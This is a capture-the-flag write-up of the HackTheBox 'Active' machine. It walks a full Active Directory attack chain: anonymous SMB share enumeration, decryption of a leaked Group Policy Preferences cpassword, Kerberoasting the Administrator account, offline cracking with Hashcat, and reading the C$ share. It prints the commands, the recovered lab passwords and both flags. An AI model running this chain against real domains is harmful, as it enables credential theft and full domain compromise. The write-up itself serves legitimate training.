# HackTheBox: Active — Full Writeup

**Difficulty:** Easy  
**OS:** Windows Server 2008 R2 SP1 / Active Directory  
**Domain:** `active.htb`  
**Primary Hostname:** `DC.active.htb`  
**Target IP:** `10.129.38.155`  
**Attacker IP:** `10.10.16.XXX`

**Primary Techniques:** anonymous SMB share enumeration, Group Policy Preferences (`cpassword`) recovery, GPP password decryption, authenticated SMB share traversal, Kerberoasting, offline TGS cracking with Hashcat, administrative SMB share access.

---

## Overview

Active is an Easy-rated Windows Active Directory machine built around a classic but still highly realistic misconfiguration chain:

1. Anonymous SMB access is permitted.
2. The exposed `Replication` share contains Group Policy Preferences data.
3. A `Groups.xml` file leaks a recoverable `cpassword` for the domain account `SVC_TGS`.
4. That credential provides authenticated access to domain resources.
5. The same account can request a roastable TGS for `Administrator`.
6. The captured Kerberos service ticket can be cracked offline.
7. The recovered `Administrator` password yields administrative access and the root flag.

From an operator’s perspective, Active is a good reminder that “easy” boxes are often built from very real mistakes:

- overly permissive anonymous SMB access,
- sensitive Group Policy Preferences artifacts left exposed,
- and a roastable service configuration tied to a privileged account.

No exploit development or memory corruption is required. The entire machine falls through directory exposure, credential recovery, and standard AD tradecraft.

---

## Reconnaissance

### Initial Service Enumeration

The first step was a focused TCP scan against the common Active Directory ports:

```bash
export RHOST=10.129.38.155

nmap -Pn -n -T4 --min-rate 2000 \
  -p 53,88,135,139,389,445,464,593,636,3268,3269 $RHOST
```

That confirmed the host exposed the expected Windows / AD services:

- `53/tcp` — DNS
- `88/tcp` — Kerberos
- `135/tcp` — MSRPC
- `139/tcp` — NetBIOS Session Service
- `389/tcp` — LDAP
- `445/tcp` — SMB
- `464/tcp` — Kerberos password change
- `593/tcp` — RPC over HTTP
- `636/tcp` — LDAPS
- `3268/tcp` — Global Catalog LDAP
- `3269/tcp` — Global Catalog LDAPS

A targeted service and version scan then established the identity of the host:

```bash
nmap -Pn -n -sCV \
  -p 53,88,135,139,389,445,464,593,636,3268,3269 $RHOST
```

Important results:

```text
53/tcp   open  domain        Microsoft DNS 6.1.7601
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb)
```

Additional host-script output also showed:

- SMB signing enabled and required
- Hostname: `DC`
- OS family: Windows Server 2008 R2 SP1

At that point the target was clearly a domain controller for `active.htb`.

### Updating Local Name Resolution

To make later SMB and Kerberos tooling cleaner, the target domain was added to `/etc/hosts`:

```bash
echo '10.129.38.155 active.htb' | sudo tee -a /etc/hosts
getent hosts active.htb
```

Verified result:

```text
10.129.38.155 active.htb
```

---

## SMB Enumeration

### Anonymous Share Listing

Since SMB was exposed, the next step was to test null-session access:

```bash
smbclient -N -L //10.129.38.155
```

The share listing succeeded anonymously and revealed the critical exposed resources:

```text
ADMIN$
C$
IPC$
NETLOGON
Replication
SYSVOL
Users
```

That was the first decisive finding. Anonymous share access on a domain controller is already a serious problem. The presence of `Replication`, `SYSVOL`, and `NETLOGON` made the likely attack path obvious.

A null-session RPC probe gave mixed results:

```bash
rpcclient -U "" -N 10.129.38.155 -c 'srvinfo;lsaquery'
```

It confirmed the host was a domain controller, but `lsaquery` itself was denied:

```text
Domain Controller
NT_STATUS_ACCESS_DENIED
```

That denial did not matter. The meaningful weakness was already the anonymous SMB read access.

---

## Initial Foothold — Group Policy Preferences via `Replication`

### Recursive Enumeration of `Replication`

The next step was to enumerate the `Replication` share recursively and look specifically for Group Policy Preferences artifacts:

```bash
mkdir -p loot/replication

smbclient -N //active.htb/Replication \
  -c 'recurse;prompt off;ls' | tee loot/replication_ls.txt
```

The directory structure included a domain policy tree under `active.htb\Policies`, and more importantly:

```text
\active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups
  Groups.xml                          A      533
```

That file is one of the standard places where Group Policy Preferences historically stored recoverable credentials.

A quick grep confirmed the artifact:

```bash
grep -Ei 'Groups\.xml|Services\.xml|Scheduledtasks\.xml|DataSources\.xml|Printers\.xml|Drives\.xml' \
  loot/replication_ls.txt
```

Result:

```text
Groups.xml
```

### Downloading and Inspecting `Groups.xml`

The file was pulled directly from the share:

```bash
smbclient -N //active.htb/Replication \
  -c 'prompt off;cd active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups; get Groups.xml loot/replication/Groups.xml'
```

Contents:

```xml
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}"><User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="active.htb\SVC_TGS" image="2" changed="2018-07-18 20:46:06" uid="{EF57DA28-5F69-4530-A59E-AAB58578219D}"><Properties action="U" newName="" fullName="" description="" cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ" changeLogon="0" noChange="1" neverExpires="1" acctDisabled="0" userName="active.htb\SVC_TGS"/></User>
</Groups>
```

Relevant extracted fields:

```text
userName="active.htb\SVC_TGS"
cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
```

This was the foothold. Anonymous access to `Replication` had exposed an encrypted but recoverable password for a real domain account.

### Decrypting the GPP Password

The `cpassword` was decrypted locally:

```bash
gpp-decrypt 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'
```

Recovered password:

```text
GPPstillStandingStrong2k18
```

That gave us the first valid domain credential:

```text
active.htb\SVC_TGS : GPPstillStandingStrong2k18
```

### Validating the Credential

The recovered password was tested against the `Users` share:

```bash
GPP_PASS='GPPstillStandingStrong2k18'

smbclient //active.htb/Users -W active.htb -U "SVC_TGS%$GPP_PASS" -c 'ls'
```

That authentication succeeded and showed the user profile directories, including:

```text
Administrator
Public
SVC_TGS
```

At that point the foothold was fully validated.

---

## Retrieving `user.txt`

Since SMB access as `SVC_TGS` was working, the most direct next step was to inspect that user’s desktop and pull the flag.

### Browsing the User Profile

```bash
smbclient //active.htb/Users -W active.htb -U "SVC_TGS%$GPP_PASS" -c 'cd SVC_TGS; ls'
```

The expected profile directories were present, including `Desktop`.

### Pulling the Flag

```bash
smbclient //active.htb/Users -W active.htb -U "SVC_TGS%$GPP_PASS" \
  -c 'cd SVC_TGS/Desktop; ls; get user.txt loot/user.txt'

cat loot/user.txt
```

Recovered user flag:

```text
27eab9a986788acf152148b744f3e1c7
```

That completed the user-side objective and confirmed the GPP credential was not just valid, but useful for meaningful access.

---

## Privilege Escalation — Kerberoasting `Administrator`

### Identifying Roastable Service Tickets

With valid domain credentials, the next step was to enumerate Service Principal Names and request roastable TGS tickets.

```bash
impacket-GetUserSPNs active.htb/SVC_TGS:"$GPP_PASS" \
  -dc-ip 10.129.38.155 \
  -request \
  -outputfile loot/kerberoast_hashes.txt | tee loot/getuserspns.txt
```

The output returned a roastable service tied to `Administrator`:

```text
ServicePrincipalName  Name           MemberOf                                                  PasswordLastSet             LastLogon
--------------------  -------------  --------------------------------------------------------  --------------------------  --------------------------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb  2018-07-18 12:06:40.351723  2026-04-24 10:39:09.632164
```

Impacket also printed:

```text
[-] CCache file is not found. Skipping...
```

That warning was benign in this context. The SPN enumeration succeeded and the roast hash was written to disk.

### Captured TGS-REP Hash

The resulting hash file contained a valid Kerberoastable TGS-REP for `Administrator`:

```text
$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*...
```

### Cracking the Ticket Offline

The captured TGS hash was cracked with Hashcat mode `13100`:

```bash
hashcat -m 13100 -a 0 loot/kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force
hashcat -m 13100 -a 0 loot/kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --show
```

Recovered password:

```text
Ticketmaster1968
```

At that point the privilege escalation was effectively complete. We had valid `Administrator` credentials for the domain controller.

---

## Root Access / Administrative Validation

### Validating Administrative Access

Rather than immediately forcing remote execution, the cleanest proof of full compromise was to authenticate to the administrative share and retrieve the root flag directly.

```bash
export ADMIN_PASS='Ticketmaster1968'

smbclient //active.htb/C$ -W active.htb -U "Administrator%$ADMIN_PASS" \
  -c 'cd Users/Administrator/Desktop; ls; get root.txt loot/root.txt'
```

The administrative SMB access worked successfully and listed:

```text
root.txt                           AR       34
```

### Retrieving the Root Flag

```bash
cat loot/root.txt
```

Recovered root flag:

```text
1c81cdb71bee9de2e5b624d8f5844af6
```

That provided direct proof of full administrative compromise of the target.

---

## Flags

### user.txt

```text
27eab9a986788acf152148b744f3e1c7
```

### root.txt

```text
1c81cdb71bee9de2e5b624d8f5844af6
```

---

## Full Attack Chain Summary

```text
Anonymous SMB access
  └─► Replication share readable
        │
        ├─► recursive enumeration of Policies tree
        │
        ├─► Groups.xml discovered under Group Policy Preferences
        │
        ├─► extract cpassword + userName
        │     └─► active.htb\SVC_TGS
        │
        ├─► gpp-decrypt
        │     └─► GPPstillStandingStrong2k18
        │
        ├─► authenticate to Users share as SVC_TGS
        │
        ├─► retrieve user.txt from SVC_TGS\Desktop
        │
        ├─► request SPNs / TGS tickets with GetUserSPNs
        │
        ├─► roastable Administrator service ticket returned
        │
        ├─► crack TGS-REP with Hashcat
        │     └─► Ticketmaster1968
        │
        ├─► authenticate to C$ as Administrator
        │
        └─► retrieve root.txt from Users\Administrator\Desktop
```

| Step | Technique | From | To |
|---|---|---|---|
| 1 | Anonymous SMB enumeration | unauthenticated user | `Replication` share |
| 2 | GPP artifact discovery | `Groups.xml` | `SVC_TGS` credential material |
| 3 | GPP `cpassword` decryption | local operator host | plaintext domain password |
| 4 | Authenticated SMB access | `SVC_TGS` | `Users` share |
| 5 | User flag retrieval | `SVC_TGS` | `user.txt` |
| 6 | Kerberoasting | `SVC_TGS` | roastable `Administrator` TGS |
| 7 | Offline cracking | Hashcat | `Administrator` plaintext password |
| 8 | Administrative SMB access | `Administrator` | `C$` |
| 9 | Root flag retrieval | `Administrator` | `root.txt` |

---

## Key Takeaways

- **Anonymous SMB access on a DC is a serious finding even before credentials appear.** On Active, that exposure reached far enough into domain replication data to expose Group Policy Preferences artifacts directly.
- **Group Policy Preferences remains dangerous wherever legacy `cpassword` artifacts persist.** The password is encrypted, but not secret. Anyone who can reach the file can recover the plaintext.
- **Credential validation matters immediately after recovery.** Testing `SVC_TGS` against SMB was the right move before pivoting into heavier Kerberos operations.
- **Kerberoasting is still powerful when service-account exposure intersects with privilege.** Once `SVC_TGS` was recovered, the box moved cleanly from foothold to privilege escalation without requiring code execution on the host.
- **Benign tool warnings should not be overinterpreted.** The Impacket ccache warning did not matter because the actual success conditions were the SPN enumeration result and the written TGS hash file.
- **A shell was not required to prove full compromise here.** Administrative SMB access to `C$` and retrieval of `root.txt` was enough to validate that the domain controller had fallen.

---

## Final Notes

Active is one of the cleaner examples of why Windows and AD misconfigurations should be treated as attack chains rather than isolated findings.

Individually, none of the weaknesses on this box are exotic:

- anonymous SMB read access,
- old Group Policy Preferences credential material,
- a roastable Kerberos service ticket,
- and a crackable password.

But chained together, they produce full domain-controller compromise with standard operator tooling and no exploit development.

From an assessment standpoint, the most important lesson is that early low-noise findings deserve serious attention. The entire box fell because the initial SMB exposure was investigated methodically instead of being treated as a dead-end “guest access” curiosity.
